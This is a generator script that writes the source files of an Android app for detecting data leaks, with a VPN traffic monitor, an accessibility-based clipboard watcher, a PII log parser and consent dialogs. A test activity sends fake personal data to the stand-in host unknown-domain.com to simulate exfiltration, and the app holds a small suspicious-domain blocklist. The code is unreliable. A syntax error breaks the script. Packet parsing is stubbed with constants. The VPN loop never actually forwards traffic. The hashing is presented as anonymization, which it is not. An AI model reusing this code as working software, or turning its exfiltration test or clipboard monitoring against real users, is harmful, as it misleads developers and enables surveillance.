import os

# Dictionary of file paths and their contents
files = {
    'DataLeakVpnService.kt': '''package com.example.dataleakprevent

import android.app.PendingIntent
import android.content.Intent
import android.net.VpnService
import android.os.ParcelFileDescriptor
import android.util.Log
import java.io.FileInputStream
import java.io.FileOutputStream
import java.net.InetSocketAddress
import java.nio.ByteBuffer
import java.nio.channels.DatagramChannel

class DataLeakVpnService : VpnService() {

    companion object {
        private const val TAG = "DataLeakVpnService"
        private const val VPN_ADDRESS = "10.0.0.2"  // Virtual IP for the VPN
        private const val VPN_ROUTE = "0.0.0.0"     // Route all traffic
        private val SUSPICIOUS_DOMAINS = setOf("unknown-domain.com")  // Extend with blocklist
        private const val UPLOAD_SIZE_THRESHOLD = 1_000_000L  // 1MB
    }

    private var vpnInterface: ParcelFileDescriptor? = null
    private var isRunning = false

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startVpn()
        return START_STICKY
    }

    private fun startVpn() {
        try {
            // Build VPN configuration
            val builder = Builder()
                .setSession("DataLeakVPN")
                .setMtu(1500)
                .addAddress(VPN_ADDRESS, 32)
                .addRoute(VPN_ROUTE, 0)
                .addDnsServer("8.8.8.8")  // Use a public DNS

            // For Android 14+, allow bypassing if needed (compliance)
            builder.allowBypass()

            // Establish VPN interface
            vpnInterface = builder.establish()
            if (vpnInterface == null) {
                Log.e(TAG, "Failed to establish VPN interface")
                return
            }

            isRunning = true
            Log.i(TAG, "VPN started")

            // Monitor traffic in a background thread
            Thread { monitorTraffic() }.start()
        } catch (e: Exception) {
            Log.e(TAG, "VPN start failed", e)
            stopSelf()
        }
    }

    private fun monitorTraffic() {
        val input = FileInputStream(vpnInterface!!.fileDescriptor)
        val output = FileOutputStream(vpnInterface!!.fileDescriptor)
        val buffer = ByteBuffer.allocate(32767)

        while (isRunning) {
            try {
                val length = input.read(buffer.array())
                if (length > 0) {
                    buffer.limit(length)
                    // Parse IP packet (simplified; use a library like jNetPcap for production)
                    val ipVersion = buffer.get(0).toInt() shr 4
                    if (ipVersion == 4) {
                        // Extract destination IP and port (simplified TCP/UDP assumption)
                        val destIp = getDestIp(buffer)
                        val destPort = getDestPort(buffer)
                        val payloadSize = length - getHeaderSize(buffer)

                        // Resolve domain if possible (use DNS resolver in production)
                        val domain = "resolved-domain.example"  // Placeholder; implement reverse DNS

                        // Apply detection heuristics
                        detectAndLog(domain, destPort, payloadSize)

                        // Forward the packet (or block if preventing)
                        output.write(buffer.array(), 0, length)
                    }
                    buffer.clear()
                }
            } catch (e: Exception) {
                Log.e(TAG, "Traffic monitoring error", e)
            }
        }
    }

    private fun detectAndLog(domain: String, port: Int, size: Int) {
        var isSuspicious = false
        val reason = StringBuilder()

        // Heuristic 1: Unknown/suspicious domain
        if (SUSPICIOUS_DOMAINS.contains(domain) || domain.contains("unknown")) {
            isSuspicious = true
            reason.append("Suspicious domain: $domain; ")
        }

        // Heuristic 2: Large upload
        if (size > UPLOAD_SIZE_THRESHOLD) {
            isSuspicious = true
            reason.append("Large upload: $size bytes; ")
        }

        if (isSuspicious) {
            // Log to Room DB (anonymized)
            val event = LeakEvent(
                timestamp = System.currentTimeMillis(),
                type = "NETWORK",
                details = "Domain: $domain, Port: $port, Size: $size",  // Metadata only
                hashedPII = "",  // No PII here; backend handles regex
                reason = reason.toString()
            )
            AppDatabase.getDatabase(this).leakEventDao().insert(event)
            Log.w(TAG, "Suspicious network activity detected: $reason")
            // Optionally prevent: close connection or notify user
        }
    }

    // Placeholder packet parsing functions (implement fully in production)
    private fun getDestIp(buffer: ByteBuffer): String = "192.168.0.1"  // Stub
    private fun getDestPort(buffer: ByteBuffer): Int = 80  // Stub
    private fun getHeaderSize(buffer: ByteBuffer): Int = 20  // IP header stub

    override fun onDestroy() {
        isRunning = false
        vpnInterface?.close()
        Log.i(TAG, "VPN stopped")
        super.onDestroy()
    }
}''',

    'DataLeakAccessibilityService.kt': '''package com.example.dataleakprevent

import android.accessibilityservice.AccessibilityService
import android.content.ClipData
import android.content.ClipboardManager
import android.content.Context
import android.view.accessibility.AccessibilityEvent
import android.widget.Toast

class DataLeakAccessibilityService : AccessibilityService() {

    companion object {
        private const val TAG = "DataLeakAccService"
    }

    private lateinit var clipboardManager: ClipboardManager

    override fun onCreate() {
        super.onCreate()
        clipboardManager = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        // Monitor for text changes or focus events (simplified)
        if (event?.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
            event?.eventType == AccessibilityEvent.TYPE_VIEW_FOCUSED) {
            checkClipboard()
        }
    }

    private fun checkClipboard() {
        val clip = clipboardManager.primaryClip
        if (clip != null && clip.itemCount > 0) {
            val text = clip.getItemAt(0).text.toString()
            // Apply heuristics: Check for PII patterns (regex in backend for privacy)
            // Here, just log metadata/hash if suspicious length or pattern hint
            if (text.length > 10) {  // Simple heuristic; extend with local regex if compliant
                val hashedText = text.hashCode().toString()  // Anonymize
                val event = LeakEvent(
                    timestamp = System.currentTimeMillis(),
                    type = "CLIPBOARD",
                    details = "Clipboard access detected, length: ${text.length}",
                    hashedPII = hashedText,
                    reason = "Potential PII in clipboard"
                )
                AppDatabase.getDatabase(this).leakEventDao().insert(event)
                Toast.makeText(this, "Suspicious clipboard activity logged", Toast.LENGTH_SHORT).show()
                // Optionally notify user or clear clipboard
            }
        }
    }

    override fun onInterrupt() {
        // Required override
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        // Configure service info in manifest or here
    }
}''',

    'AppDatabase.kt': '''package com.example.dataleakprevent

import android.content.Context
import androidx.room.Database
import androidx.room.Room
import androidx.room.RoomDatabase

@Database(entities = [LeakEvent::class], version = 1, exportSchema = false)
abstract class AppDatabase : RoomDatabase() {
    abstract fun leakEventDao(): LeakEventDao

    companion object {
        @Volatile
        private var INSTANCE: AppDatabase? = null

        fun getDatabase(context: Context): AppDatabase {
            return INSTANCE ?: synchronized(this) {
                val instance = Room.databaseBuilder(
                    context.applicationContext,
                    AppDatabase::class.java,
                    "leak_database"
                ).build()
                INSTANCE = instance
                instance
            }
        }
    }
}''',

    'LeakEvent.kt': '''package com.example.dataleakprevent

import androidx.room.Entity
import androidx.room.PrimaryKey

@Entity(tableName = "leak_events")
data class LeakEvent(
    @PrimaryKey(autoGenerate = true) val id: Int = 0,
    val timestamp: Long,
    val type: String,  // e.g., "NETWORK", "CLIPBOARD"
    val details: String,  // Metadata only
    val hashedPII: String,  // Hashed for anonymization
    val reason: String
)''',

    'LeakEventDao.kt': '''package com.example.dataleakprevent

import androidx.room.Dao
import androidx.room.Insert
import androidx.room.Query

@Dao
interface LeakEventDao {
    @Insert
    fun insert(event: LeakEvent)

    @Query("SELECT * FROM leak_events ORDER BY timestamp DESC")
    fun getAll(): List<LeakEvent>

    // Add export function: e.g., to JSON for backend
    fun exportLogs(): String {
        val logs = getAll()
        return logs.joinToString("\\n") { "${it.timestamp},${it.type},${it.details},${it.hashedPII},${it.reason}" }  // CSV for simplicity
    }
}''',

    'log_parser.py': '''import re
import json
import sys

# Regex patterns for PII (emails, phones, credit cards)
EMAIL_REGEX = re.compile(r'[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+')
PHONE_REGEX = re.compile(r'\\b(?:\\+?(\\d{1,3}))?[-. (]*(\\d{3})?[-. )]*(\\d{3})?[-. ]*(\\d{4})\\b')
CREDIT_CARD_REGEX = re.compile(r'\\b(?:\\d[ -]*?){13,16}\\b')  # Simple; use more robust in prod

def parse_logs(log_file):
    suspicious_events = []
    with open(log_file, 'r') as f:
        for line in f:
            parts = line.strip().split(',')
            if len(parts) != 5:
                continue
            timestamp, event_type, details, hashed_pii, reason = parts

            # Check details for PII (app logs metadata, but if any text slips, detect)
            pii_found = []
            if EMAIL_REGEX.search(details):
                pii_found.append("Email")
            if PHONE_REGEX.search(details):
                pii_found.append("Phone")
            if CREDIT_CARD_REGEX.search(details):
                pii_found.append("Credit Card")

            if pii_found:
                suspicious_events.append({
                    "timestamp": timestamp,
                    "type": event_type,
                    "details": details,  # Still metadata; no raw PII assumed
                    "hashed_pii": hashed_pii,
                    "reason": reason + " | PII: " + ", ".join(pii_found)
                })

    return suspicious_events

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python log_parser.py <log_file.csv>")
        sys.exit(1)

    log_file = sys.argv[1]
    events = parse_logs(log_file)
    print(json.dumps(events, indent=4))
    # Save to file: with open('suspicious.json', 'w') as f: json.dump(events, f)''',

    'TestMainActivity.kt': '''package com.example.leaktest

import android.os.Bundle
import android.widget.Button
import androidx.appcompat.app.AppCompatActivity
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import java.io.IOException
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)  // Assume a button in layout

        findViewById<Button>(R.id.btn_simulate_leak).setOnClickListener {
            simulateLeak()
        }
    }

    private fun simulateLeak() {
        thread {
            val client = OkHttpClient()
            val fakeData = """
                {
                    "email": "test@example.com",
                    "phone": "+1-555-123-4567",
                    "credit_card": "4111111111111111"
                }
            """.trimIndent()
            val request = Request.Builder()
                .url("https://unknown-domain.com/leak")  // Suspicious domain
                .post(fakeData.toRequestBody())
                .build()

            try {
                client.newCall(request).execute()
            } catch (e: IOException) {
                // Ignore
            }
        }
    }
}''',

    # Additional snippets; you can add to MainActivity.kt manually
    'MainActivitySnippet.kt': '''// Snippet for consent flows in MainActivity.kt of the main app
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.AlertDialog
import android.content.Intent
import android.provider.Settings
import android.view.accessibility.AccessibilityManager

private fun requestAccessibilityConsent() {
    AlertDialog.Builder(this)
        .setTitle("Enable Accessibility Service")
        .setMessage("This app needs accessibility access to monitor clipboard for data leaks. We only log anonymized metadata with your consent. No raw data is stored.")
        .setPositiveButton("Enable") { _, _ ->
            val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            startActivity(intent)
        }
        .setNegativeButton("Cancel", null)
        .show()
}

private fun isAccessibilityEnabled(): Boolean {
    val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
    val enabledServices = am.getEnabledAccessibilityServiceList(AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
    return enabledServices.any { it.id.contains(packageName) }
}

// Call in onCreate or button click: if (!isAccessibilityEnabled()) requestAccessibilityConsent()

private fun requestVpnConsent() {
    AlertDialog.Builder(this)
        .setTitle("Enable VPN Service")
        .setMessage("This app uses a local VPN to monitor network traffic metadata for data leaks. No raw data is captured. Consent required.")
        .setPositiveButton("Enable") { _, _ ->
            val intent = VpnService.prepare(this)
            if (intent != null) {
                startActivityForResult(intent, VPN_REQUEST_CODE)
            } else {
                startService(Intent(this, DataLeakVpnService::class.java))
            }
        }
        .setNegativeButton("Cancel", null)
        .show()
}

// In onActivityResult: if (requestCode == VPN_REQUEST_CODE && resultCode == RESULT_OK) startService(...)''',

    # XML files
    'accessibility_service_config.xml': '''<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:description="@string/accessibility_desc"
    android:accessibilityEventTypes="typeViewTextChanged|typeViewFocused"
    android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault"
    android:canRetrieveWindowContent="true" />''',

    # Manifest snippets; add to AndroidManifest.xml manually
    'ManifestSnippets.xml': '''<!-- For VPNService -->
<service android:name=".DataLeakVpnService"
         android:permission="android.permission.BIND_VPN_SERVICE">
    <intent-filter>
        <action android:name="android.net.VpnService" />
    </intent-filter>
</service>

<!-- For AccessibilityService -->
<service android:name=".DataLeakAccessibilityService"
         android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
         android:label="Data Leak Accessibility">
    <intent-filter>
        <action android:name="android.accessibilityservice.AccessibilityService" />
    </intent-filter>
    <meta-data android:name="android.accessibilityservice"
               android:resource="@xml/accessibility_service_config" />
</service>'''
}

# Create files
for filename, content in files.items():9
    with open(filename, 'w', encoding='utf-8') as f:
        f.write(content)
    print(f"Created file: {filename}")

# Note: For the test app, create a separate project and use TestMainActivity.kt as MainActivity.kt.
# For XML, place accessibility_service_config.xml in res/xml/.
# Manifest snippets go in AndroidManifest.xml.